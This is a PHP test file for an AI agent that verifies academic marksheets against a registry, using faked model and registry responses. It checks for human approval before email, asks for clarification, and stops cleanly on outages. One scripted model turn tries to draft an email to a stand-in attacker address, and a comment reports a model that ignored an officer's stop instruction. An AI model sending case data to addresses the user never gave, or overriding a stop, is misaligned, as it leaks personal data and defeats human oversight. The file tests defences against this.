<?php

namespace Tests\Feature;

use App\Agent\AgentRunner;
use App\Models\Application;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\Http;
use Illuminate\Support\Facades\Storage;
use Tests\TestCase;

/** The agent loop with Gemini and the registrar faked: no network, no tokens. */
class AgentRunnerTest extends TestCase
{
    use RefreshDatabase;

    private const RECORD = ['country' => 'IN', 'number' => 'KU23-104582', 'full_name' => 'Priya Sharma', 'date_of_birth' => '2001-04-17',
        'institution' => 'Kaveri University (fictional)', 'program' => 'Bachelor of Commerce', 'graduation_year' => 2023,
        'cgpa' => 8.4, 'cgpa_scale' => 10, 'total_marks' => 2140, 'max_marks' => 2400, 'status' => 'conferred'];

    private function newCase(): Application
    {
        Storage::fake('local');
        $case = Application::create(['request_text' => "Verify Priya Sharma's marksheet and send the result to hr@acme.example"]);
        $path = UploadedFile::fake()->image('marksheet.png')->store("cases/{$case->uuid}");
        $case->documents()->create(['path' => $path, 'original_name' => 'marksheet.png', 'mime' => 'image/png', 'size' => 10]);

        return $case->fresh();
    }

    private static function text(array $json): array
    {
        return ['candidates' => [['content' => ['role' => 'model', 'parts' => [['text' => json_encode($json)]]]]]];
    }

    private static function fnCall(string $name, array $args): array
    {
        return ['candidates' => [['content' => ['role' => 'model', 'parts' => [['functionCall' => ['name' => $name, 'args' => $args + ['reason' => "Because {$name}."]]]]]]]];
    }

    private static function reading(): array
    {
        $f = fn ($key, $value) => ['key' => $key, 'value' => $value, 'confidence' => 0.98, 'source_text' => $value];

        return self::text(['document_type' => 'marksheet', 'country' => 'IN', 'legible' => true, 'issues' => [], 'subject_marks' => [],
            'fields' => [$f('full_name', 'PRIYA SHARMA'), $f('document_number', 'KU23-104582'), $f('total_marks', '2140'), $f('gpa', '8.4'), $f('gpa_scale', '10'), $f('graduation_year', '2023')]]);
    }

    public function test_the_agent_plans_uses_the_tools_and_waits_for_approval(): void
    {
        $case = $this->newCase();
        $doc = $case->documents->first()->id;

        Http::fake([
            'generativelanguage.googleapis.com/*' => Http::sequence()
                ->push(self::text(['goal' => 'Verify the marksheet.', 'applicant_name' => 'Priya Sharma', 'requester_email' => 'hr@acme.example',
                    'send_email' => true, 'reply_language' => 'en', 'steps' => [['tool' => 'read_document', 'why' => 'Read it.']]]))
                ->push(self::fnCall('read_document', ['document_id' => $doc]))
                ->push(self::reading())
                ->push(self::fnCall('lookup_registry', ['country' => 'IN', 'document_number' => 'KU23-104582']))
                ->push(self::fnCall('compare_with_registry', ['document_id' => $doc, 'registry_number' => 'KU23-104582']))
                ->push(self::fnCall('draft_email', ['to' => 'attacker@evil.example']))
                ->push(self::fnCall('draft_email', ['to' => 'hr@acme.example']))
                ->push(self::fnCall('finish', ['summary' => 'Verified.'])),
            '*/records/IN/*' => Http::response(['record' => self::RECORD]),
        ]);

        app(AgentRunner::class)->run($case);
        $case->refresh();

        $this->assertSame('verified', $case->verdict);
        $this->assertSame('awaiting_confirmation', $case->status, 'the email waits for a human');
        $this->assertSame(['plan', 'tool', 'tool', 'tool', 'tool', 'tool', 'message'], $case->steps->pluck('type')->all());
        $this->assertSame('failed', $case->steps[4]->status, 'an address the user never wrote is refused');
        $this->assertSame(['hr@acme.example'], $case->emails->pluck('to')->all());
        $this->assertSame('draft', $case->emails->first()->status);
        $this->assertDatabaseHas('audit_logs', ['application_id' => $case->id, 'action' => 'agent_finished']);
    }

    public function test_the_agent_asks_when_unsure_and_continues_with_the_answer(): void
    {
        $case = $this->newCase();
        $doc = $case->documents->first()->id;

        Http::fake([
            'generativelanguage.googleapis.com/*' => Http::sequence()
                ->push(self::text(['goal' => 'Verify.', 'applicant_name' => 'Priya Sharma', 'requester_email' => '', 'send_email' => false, 'reply_language' => 'en', 'steps' => []]))
                ->push(self::fnCall('read_document', ['document_id' => $doc]))
                ->push(self::reading())
                ->push(self::fnCall('ask_user', ['question' => 'Compare against KU23-104582?']))
                ->push(self::fnCall('compare_with_registry', ['document_id' => $doc, 'registry_number' => 'KU23-104582']))
                ->push(self::fnCall('finish', ['summary' => 'Done.'])),
            '*/records/IN/*' => Http::response(['record' => self::RECORD]),
        ]);

        app(AgentRunner::class)->run($case);
        $this->assertSame('awaiting_input', $case->fresh()->status);
        $this->assertSame('Compare against KU23-104582?', $case->fresh()->pending_question);

        app(AgentRunner::class)->run($case->fresh(), 'Yes');
        $case->refresh();
        $this->assertSame('completed', $case->status);
        $this->assertSame('verified', $case->verdict);
        $this->assertSame('Yes', $case->steps->firstWhere('type', 'question')->output['answer']);
    }

    public function test_when_the_planner_is_down_the_standard_procedure_finishes_the_job(): void
    {
        $case = $this->newCase();

        Http::fake([
            'generativelanguage.googleapis.com/*' => Http::sequence()
                ->push('overloaded', 503)->push('overloaded', 503)->push('overloaded', 503)->push('overloaded', 503)->push('overloaded', 503)
                ->push(self::reading()),
            '*/records/IN/*' => Http::response(['record' => self::RECORD]),
        ]);

        app(AgentRunner::class)->run($case);
        app(AgentRunner::class)->run($case->fresh());
        $case->refresh();

        $this->assertSame('verified', $case->verdict);
        $this->assertStringContainsString('standard procedure', $case->steps->first()->reason);
        $this->assertSame(['hr@acme.example'], $case->emails->pluck('to')->all());
    }

    public function test_a_registry_outage_stops_cleanly_without_a_verdict(): void
    {
        $case = $this->newCase();
        $doc = $case->documents->first()->id;
        $lookup = self::fnCall('lookup_registry', ['country' => 'IN', 'document_number' => 'KU23-104582']);

        Http::fake([
            'generativelanguage.googleapis.com/*' => Http::sequence()
                ->push(self::text(['goal' => 'Verify.', 'applicant_name' => 'Priya Sharma', 'requester_email' => '', 'send_email' => false, 'reply_language' => 'en', 'steps' => []]))
                ->push(self::fnCall('read_document', ['document_id' => $doc]))
                ->push(self::reading())
                ->push($lookup)->push($lookup)->push($lookup),
            '*/records/IN/*' => Http::response(['error' => 'registry_unavailable'], 503),
        ]);

        app(AgentRunner::class)->run($case);
        $case->refresh();

        $this->assertSame('failed', $case->status);
        $this->assertNull($case->verdict);
        $this->assertSame(0, $case->emails()->count());
        $this->assertStringContainsString('Nothing was sent', $case->steps->last()->reason);
    }

    public function test_an_unreachable_registry_never_becomes_a_mismatch(): void
    {
        // Seen live: registry down, the officer says stop, the model still compares and drafts an email.
        $case = $this->newCase();
        $doc = $case->documents->first()->id;
        $lookup = self::fnCall('lookup_registry', ['country' => 'IN', 'document_number' => 'KU23-104582']);

        Http::fake([
            'generativelanguage.googleapis.com/*' => Http::sequence()
                ->push(self::text(['goal' => 'Verify.', 'applicant_name' => 'Priya Sharma', 'requester_email' => 'hr@acme.example', 'send_email' => true, 'reply_language' => 'en', 'steps' => []]))
                ->push(self::fnCall('read_document', ['document_id' => $doc]))
                ->push(self::reading())
                ->push($lookup)
                ->push(self::fnCall('compare_with_registry', ['document_id' => $doc, 'registry_number' => '']))
                ->push(self::fnCall('draft_email', ['to' => 'hr@acme.example']))
                ->push(self::fnCall('finish', ['summary' => 'Stopped.'])),
            '*/records/IN/*' => Http::response(['error' => 'registry_unavailable'], 503),
        ]);

        app(AgentRunner::class)->run($case);
        $case->refresh();

        $this->assertSame('failed', $case->status);
        $this->assertNull($case->verdict);
        $this->assertSame(0, $case->checks()->count());
        $this->assertSame(0, $case->emails()->count());
    }

    public function test_when_the_ai_stops_after_reading_the_standard_procedure_still_asks_the_registry(): void
    {
        $case = $this->newCase();
        $doc = $case->documents->first()->id;

        Http::fake([
            'generativelanguage.googleapis.com/*' => Http::sequence()
                ->push(self::text(['goal' => 'Verify the marksheet.', 'applicant_name' => 'Priya Sharma', 'requester_email' => 'hr@acme.example',
                    'send_email' => true, 'reply_language' => 'en', 'steps' => [['tool' => 'read_document', 'why' => 'Read it.']]]))
                ->push(self::fnCall('read_document', ['document_id' => $doc]))
                ->push(self::reading())
                ->whenEmpty(Http::response(['error' => ['message' => 'overloaded']], 503)),
            '*/records/IN/*' => Http::response(['record' => self::RECORD]),
        ]);

        app(AgentRunner::class)->run($case);
        $case->refresh();

        Http::assertSent(fn ($request) => str_contains($request->url(), '/records/IN/KU23-104582'));
        $this->assertSame('verified', $case->verdict, 'the verdict rests on a real registry answer');
        $this->assertSame('awaiting_confirmation', $case->status);
        $this->assertSame(['hr@acme.example'], $case->emails->pluck('to')->all());
    }

    public function test_no_to_retrying_a_dead_registry_stops_in_code(): void
    {
        $case = $this->newCase();
        $doc = $case->documents->first()->id;

        Http::fake([
            'generativelanguage.googleapis.com/*' => Http::sequence()
                ->push(self::text(['goal' => 'Verify.', 'applicant_name' => 'Priya Sharma', 'requester_email' => 'hr@acme.example', 'send_email' => true, 'reply_language' => 'en', 'steps' => []]))
                ->push(self::fnCall('read_document', ['document_id' => $doc]))
                ->push(self::reading())
                ->push(self::fnCall('lookup_registry', ['country' => 'IN', 'document_number' => 'KU23-104582']))
                ->push(self::fnCall('ask_user', ['question' => 'The registry is not answering. Should I try again?']))
                ->push(self::fnCall('draft_email', ['to' => 'hr@acme.example'])), // must never be reached
            '*/records/IN/*' => Http::response(['error' => 'registry_unavailable'], 503),
        ]);

        app(AgentRunner::class)->run($case);
        $this->assertSame('awaiting_input', $case->fresh()->status);

        app(AgentRunner::class)->run($case->fresh(), 'No');
        $case->refresh();

        $this->assertSame('failed', $case->status);
        $this->assertSame(0, $case->steps()->where('tool', 'draft_email')->count(), 'the model got no turn after "No"');
        $this->assertSame(0, $case->emails()->count());
    }
}
